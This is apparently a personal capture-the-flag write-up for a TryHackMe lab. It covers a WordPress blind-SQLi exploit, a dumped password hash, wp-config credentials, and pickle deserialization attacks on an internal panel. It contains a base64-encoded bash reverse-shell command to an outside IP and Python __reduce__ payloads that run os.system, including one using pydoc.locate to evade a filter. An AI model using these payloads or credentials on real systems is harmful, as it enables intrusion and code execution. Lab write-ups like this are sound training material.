 | [!] Title: WP < 7.0.3 - Contributor+ Stored XSS via Gutenberg Post Content Block
 |     Fixed in: 6.9.6
 |     References:
 |      - https://wpscan.com/vulnerability/0e68351c-aba1-4953-92a3-ebeb72d53847
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-3-release/
 |
 | [!] Title: WP < 7.0.4 - Author+ RCE via PDF Upload
 |     Fixed in: 6.9.7
 |     References:
 |      - https://wpscan.com/vulnerability/5061a614-ee26-422a-b4e8-ec88b96bb3cd
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2026-65640
 |      - https://wordpress.org/news/2026/08/wordpress-7-0-4-release/

[+] WordPress theme in use: twentytwentyfive
 | Location: http://10.48.131.39/wp-content/themes/twentytwentyfive/
 | Latest Version: 1.5 (up to date)
 | Last Updated: 2026-05-20T00:00:00.000Z
 | Readme: http://10.48.131.39/wp-content/themes/twentytwentyfive/readme.txt
 | [!] Directory listing is enabled
 | Style URL: http://10.48.131.39/wp-content/themes/twentytwentyfive/style.css
 | Style Name: Twenty Twenty-Five
 | Style URI: https://wordpress.org/themes/twentytwentyfive/
 | Description: Twenty Twenty-Five emphasizes simplicity and adaptability. It offers flexible design options, suppor...
 | Author: the WordPress team
 | Author URI: https://wordpress.org
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | Version: 1.5 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://10.48.131.39/wp-content/themes/twentytwentyfive/style.css, Match: 'Version: 1.5'

[+] Enumerating All Plugins (via Passive Methods)
[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] *
 | Location: http://10.48.131.39/wp-content/plugins/*/
 |
 | Found By: Urls In Homepage (Passive Detection)
 |
 | The version could not be determined.

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:01 <===============================================================================================================> (137 / 137) 100.00% Time: 00:00:01

[i] No Config Backups Found.

[+] WPScan DB API OK
 | Plan: free
 | Requests Done (during the scan): 3
 | Requests Remaining: 22

[+] Finished: Mon Aug 24 13:06:11 2026
[+] Requests Done: 180
[+] Cached Requests: 5
[+] Data Sent: 45.07 KB
[+] Data Received: 282.085 KB
[+] Memory used: 254.398 MB
[+] Elapsed time: 00:00:13
```



then
## dirsearch
```
1 -    0B  - /index.php  ->  http://10.48.131.39/
[13:14:58] 404 -   72KB - /index.php/login/
[13:14:59] 200 -    7KB - /license.txt
[13:15:08] 200 -    3KB - /readme.html
[13:15:10] 403 -  277B  - /server-status
[13:15:10] 403 -  277B  - /server-status/
[13:15:19] 301 -  315B  - /wp-admin  ->  http://10.48.131.39/wp-admin/
[13:15:19] 400 -    1B  - /wp-admin/admin-ajax.php
[13:15:19] 302 -    0B  - /wp-admin/  ->  http://10.48.131.39/wp-login.php?redirect_to=http%3A%2F%2F10.48.131.39%2Fwp-admin%2F&reauth=1
[13:15:19] 409 -    3KB - /wp-admin/setup-config.php
[13:15:19] 200 -    0B  - /wp-config.php
[13:15:19] 200 -  502B  - /wp-admin/install.php
[13:15:19] 301 -  317B  - /wp-content  ->  http://10.48.131.39/wp-content/
[13:15:19] 200 -    0B  - /wp-content/
[13:15:19] 200 -  412B  - /wp-content/upgrade/
[13:15:19] 200 -  456B  - /wp-content/uploads/
[13:15:19] 200 -   84B  - /wp-content/plugins/akismet/akismet.php
[13:15:19] 200 -    0B  - /wp-content/plugins/hello.php
[13:15:19] 301 -  318B  - /wp-includes  ->  http://10.48.131.39/wp-includes/
[13:15:19] 200 -    0B  - /wp-includes/rss-functions.php
[13:15:19] 200 -    0B  - /wp-cron.php
[13:15:19] 200 -    4KB - /wp-includes/
[13:15:19] 200 -    2KB - /wp-login.php
[13:15:19] 302 -    0B  - /wp-signup.php  ->  http://10.48.131.39/wp-login.php?action=register
[13:15:19] 405 -   42B  - /xmlrpc.php
```

## port 80 - wordpress site
![46](46.png)

Start checking from 1st:
```
 | [!] Title: WP < 7.0.2 - Facilitated SQLi
 |     Fixed in: 6.9.5
 |     References:
 |      - https://wpscan.com/vulnerability/82a6c423-547b-4910-aea5-044070b08949
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2026-60137
 |      - https://wordpress.org/news/2026/07/wordpress-7-0-2-release/
 |      - https://github.com/WordPress/wordpress-develop/security/advisories/GHSA-fpp7-x2x2-2mjf
```

and found:
![47](47.png)

and using github poc for this : https://github.com/ZephrFish/wp2shell-scanner
And got,
```
┌─[mayomacam@parrot]─[~/Documents/tryhackme/overflow-the-jackpot-ctf/challange4-agentp/wp2shell-scanner]
└──╼ $python wp2shell.py --scan http://10.48.131.39/

  _____          _         ____
 |__  /___ _ __ | |__  _ _/ ___|  ___  ___
   / // _ \ '_ \| '_ \| '__\___ \ / _ \/ __|
  / /|  __/ |_) | | | | |   ___) |  __/ (__
 /____\___| .__/|_| |_|_|  |____/ \___|\___|
          |_|       wp2shell  -  ZephrSec

[*] scanning 1 host(s) for wp2shell exposure ...
http://10.48.131.39/                     VULNERABLE (RCE, CVE-2026-63030 (+ CVE-2026-60137))  [6.9]
┌─[mayomacam@parrot]─[~/Documents/tryhackme/overflow-the-jackpot-ctf/challange4-agentp/wp2shell-scanner]
└──╼ $python wp2shell.py --check http://10.48.131.39/

  _____          _         ____
 |__  /___ _ __ | |__  _ _/ ___|  ___  ___
   / // _ \ '_ \| '_ \| '__\___ \ / _ \/ __|
  / /|  __/ |_) | | | | |   ___) |  __/ (__
 /____\___| .__/|_| |_|_|  |____/ \___|\___|
          |_|       wp2shell  -  ZephrSec

[*] confirming blind SQLi (time-based differential) ...
[*] baseline fast(1=0)=0.146s  slow(1=1)=0.442s  margin=0.296s
[+] VULNERABLE — blind time-based SQLi confirmed (CVE-2026-60137 via CVE-2026-63030)
┌─[mayomacam@parrot]─[~/Documents/tryhackme/overflow-the-jackpot-ctf/challange4-agentp/wp2shell-scanner]
└──╼ $python wp2shell.py --read http://10.48.131.39/

  _____          _         ____
 |__  /___ _ __ | |__  _ _/ ___|  ___  ___
   / // _ \ '_ \| '_ \| '__\___ \ / _ \/ __|
  / /|  __/ |_) | | | | |   ___) |  __/ (__
 /____\___| .__/|_| |_|_|  |____/ \___|\___|
          |_|       wp2shell  -  ZephrSec

[*] calibrating blind-SQLi timing oracle ...
[*] extracting via blind SQLi: SELECT CONCAT_WS(0x3a,user_login,user_pass) FROM wp_users ORDER BY ID ASC LIMIT 1
[+] heinz:$wp$2y$10$.BrQfOVjT99Dym42SPtG..4JAENmluiY0CXlu/z6EnJMkizaze4ZW
```

And we got our first creds data.
### user1 - norm
Then try to get test, if can run commands,
![48](48.png)

First shell,
![49](49.png)

and got mysql user details.
```
// ** Database settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define( 'DB_NAME', 'wordpress' );

/** Database username */
define( 'DB_USER', 'wpuser' );

/** Database password */
define( 'DB_PASSWORD', 'wp_WjURfdI' );

/** Database hostname */
define( 'DB_HOST', 'localhost' );

/** Database charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );

/** The database collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );

/**#@+
 * Authentication unique keys and salts.
 *
 * Change these to different unique phrases! You can generate these using
 * the {@link https://api.wordpress.org/secret-key/1.1/salt/ WordPress.org secret-key service}.
 *
 * You can change these at any point in time to invalidate all existing cookies.
 * This will force all users to have to log in again.
 *
 * @since 2.6.0
 */
define( 'AUTH_KEY',          'I9xUEHzHFrz]7%^skFYxfp7yf<S1pUX34MwsjO`Q[[#}jFu^4fh6%z$*tcfIv37q' );
define( 'SECURE_AUTH_KEY',   'b+*h8- l}KbC/!lUsLY@PCIjS9{&%k8_do~5=6xt>KV|G*~dG0c*${/k`g#&)Ph@' );
define( 'LOGGED_IN_KEY',     'rQdkSxCTXHjm>Py6jPSD>igzKUagx[=Jh@a4xk#_xlNV|EF_.O}@a`&%j/u~%Pl?' );
define( 'NONCE_KEY',         'i,WH<0:oqj8TT;=FN~vAV}q*h5cd>.0bQTS^?2 .{du^wJJ=^%w:~?3?W:2EQ7=C' );
define( 'AUTH_SALT',         '|+ tU1bL-ToNMAG7+UD@I_u:DPOoQYSy>e|t~?gTOZ36BPqvB24cFji MNo7Yx#X' );
define( 'SECURE_AUTH_SALT',  'RTh]LAJ>rMT{BI6+C<`}l93s,1Ccs8!/jxHD,omh{%&6K2qMR}?o?x1+:xxXe=*<' );
define( 'LOGGED_IN_SALT',    '9xO6TA=W$_~g3XHH}EL,fM_ttW++PCw93S-H:Z[O=XoTR=R+>5x(}AV_$uY/n@bw' );
define( 'NONCE_SALT',        'd) (UAhi`|O0jM|do-Lmf];1|>XduffRn.o?rmeFd}V9TrwnC!4d:t4.*O,1Q.HX' );
define( 'WP_CACHE_KEY_SALT', 'qqOM?a&Sm7n/JHX]B!#^Zl<&Fq0FU{K|}M@UuR[KjG-u;})zt#O^+#Sa<meTb_YJ' );
```

then check mysql for other things.
![50](50.png)

and find creds.
![51](51.png)

And got user `norm`.
![52](52.png)

## user2 - venessa
![53](53.png)

Find that venessa is running python webapp on port `8700`. so using chisel to access it locally.
![54](54.png)

i thought it is secret for this site login, but no, it's `| norm      | N0rm_th3_r0b0t_2026 | ssh sync target for the -inator newsletter cron |` for ssh newsletter cron.
while in process
```
root         610  0.0  0.2  93472 11652 ?        Ss   09:33   0:00 /usr/bin/python3 /opt/evilinc/c2/tasking_server.py
root         611  0.0  0.3  25012 14832 ?        Ss   09:33   0:00 /usr/bin/python3 /opt/evilinc/c2/heartbeat.py
root         612  0.0  0.1   8016  5528 ?        Ss   09:33   0:00 /opt/evilinc/implant
vanessa      614  0.0  0.6 110876 26588 ?        Ssl  09:33   0:00 /usr/bin/python3 /usr/bin/gunicorn --bind 127.0.0.1:8700 --workers 2 app:app
```

found these files, but can't access them.
while found these: 
```
norm@tryhackme-2404:/etc/systemd/system$ cat evil*
[Unit]
Description=Evil Inc. tasking queue (root, loopback unix socket)
After=network.target

[Service]
User=root
Group=root
WorkingDirectory=/opt/evilinc/c2
ExecStart=/usr/bin/python3 /opt/evilinc/c2/tasking_server.py
Restart=always
RestartSec=2
RuntimeDirectory=evilinc
RuntimeDirectoryMode=0755

[Install]
WantedBy=multi-user.target




[Unit]
Description=Evil Inc. tasking heartbeat
After=evilinc-c2.service
Requires=evilinc-c2.service
[Service]
User=root
WorkingDirectory=/opt/evilinc/c2
ExecStart=/usr/bin/python3 /opt/evilinc/c2/heartbeat.py
Restart=always
RestartSec=5
[Install]
WantedBy=multi-user.target




[Unit]
Description=Evil Inc. root tasking implant
After=evilinc-c2.service
Requires=evilinc-c2.service
[Service]
User=root
ExecStart=/opt/evilinc/implant
Restart=always
RestartSec=3
[Install]
WantedBy=multi-user.target




[Unit]
Description=Evil Inc. -inator Control Panel (internal, loopback only)
After=network.target

[Service]
User=vanessa
Group=vanessa
WorkingDirectory=/var/www/evilinc-panel
Environment=EIC_PANEL_CONF=/etc/evilinc/panel.conf
ExecStart=/usr/bin/gunicorn --bind 127.0.0.1:8700 --workers 2 app:app
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
```
And found that conf file, and got secret for operator,
![56](56.png)

and then try login with it,
![57](57.png)

next, try to export something,
```
{"blueprint":"gASVRgAAAAAAAAB9lCiMBG5hbWWUjA5Nb250aGx5IERpZ2VzdJSMCHNlY3Rpb25zlF2UKIwFaW50cm+UjAdzY2hlbWVzlIwFb3V0cm+UZXUu"}
```

The prefix:
```
gASV
```
is a strong clue for Python pickle protocol 4 serialized through Base64.
so,
```
import base64
import pickle

data = base64.b64decode(
    "gASVRgAAAAAAAAB9lCiMBG5hbWWUjA5Nb250aGx5IERpZ2VzdJSMCHNlY3Rpb25zlF2UKIwFaW50cm+UjAdzY2hlbWVzlIwFb3V0cm+UZXUu"
)

obj = pickle.loads(data)
print(obj)
```
would produce the dictionary,
```
{
    "name": "Monthly Digest",
    "sections": [
        "intro",
        "schemes",
        "outro"
    ]
}
```

and used this script:
```
#!/usr/bin/env python3

import argparse
import base64
import pickle
import ast


def decode_value(value):
    try:
        decoded_bytes = base64.b64decode(value)
        obj = pickle.loads(decoded_bytes)

        print("[+] Decoded object:")
        print(repr(obj))

    except Exception as e:
        print(f"[-] Decode failed: {e}")


def encode_value(value):
    try:
        # Convert command-line representation into a Python object
        obj = ast.literal_eval(value)

        # Pickle it
        pickled = pickle.dumps(obj, protocol=4)

        # Base64 encode
        encoded = base64.b64encode(pickled).decode()

        print("[+] Base64 encoded pickle:")
        print(encoded)

    except Exception as e:
        print(f"[-] Encode failed: {e}")


def main():
    parser = argparse.ArgumentParser(
        description="Base64 Pickle encoder/decoder"
    )

    group = parser.add_mutually_exclusive_group(required=True)

    group.add_argument(
        "-d",
        "--decode",
        metavar="VALUE",
        help="Decode Base64-encoded pickle"
    )

    group.add_argument(
        "-e",
        "--encode",
        metavar="VALUE",
        help="Encode a Python object as Base64-encoded pickle"
    )

    args = parser.parse_args()

    if args.decode:
        decode_value(args.decode)

    elif args.encode:
        encode_value(args.encode)


if __name__ == "__main__":
    main()
```

next, let's try something:
```
{
    "name": "Monthly Digest",
    "sections": [
        "intro",
        "schemes",
        "outro"
    ],
    "intro" : "id"
}

or 

{'name':'MonthlyDigest','sections':['intro','schemes','outro'],'intro':'id'}
```

and i don't know about them so chekc oniline,
![57](57.png)

so write a new `-inator`,
```
{'name':'MonthlyDigest','sections':{'intro':'testing','schemes':'printf KGJhc2ggPiYgL2Rldi90Y3AvMTkyLjE2OC4xNjkuMzEvNDQ0NCAwPiYxKSAm|base64 -d|bash','outro':'yup'}}
```
and
![59](59.png)

and how i can abuse it, i come across this : https://medium.com/@burakdemir1/python-pickle-serialization-vulnerabilities-ca10613f1705
and let's try using this.
```
import base64
import pickle
import os

class Malicious:
    def __reduce__(self):
        return (os.system, ('cp /etc/passwd /tmp/hello',))  

payload = pickle.dumps(Malicious())
encoded_data = base64.b64encode(payload).decode()


print(encoded_data)
```

![60](60.png)

but finally got error.
![61](61.png)

then using pip list get all pip modules can we get.
while `os`, `subprocess`, `shutil`, and others too, but all failed.
then search for more ways online come across this : https://github.com/summitt/burp-ysoserial
![62](62.png)

It's sending code as `$(id)` to run them, let's test it. nothing working here. So, next
```
not everything that accepts your input is as careful about what it does with it.
```

this clue tells us:
```
file creation/write
file copying
file reading
process creation
dynamic importing
```

I already tried other, what's left is : dynamic importing
Here, let's check pydoc.
```
import base64
import pickle
import pydoc

class Malicious:
    def __reduce__(self):
        return (pydoc.locate, ("os.system",))
        
class Test:
    def __reduce__(self):
        return (Malicious, ('cp /etc/passwd /tmp/hello',))    
        
payload = pickle.dumps(Test())
encoded_data = base64.b64encode(payload).decode()
print(encoded_data)
```

which gives
```
gASVJAAAAAAAAACMBXB5ZG9jlIwGbG9jYXRllJOUjAlvcy5zeXN0ZW2UhZRSlC4=
```
and find location of that,
![63](63.png)







operator_secret = b3hind_sch3dul3_th1s_m0nth

norm      | N0rm_th3_r0b0t_2026
flag1 - EVILINC{n0rm_r34ds_th3_db_l1k3_4_g00d_r0b0t}





 








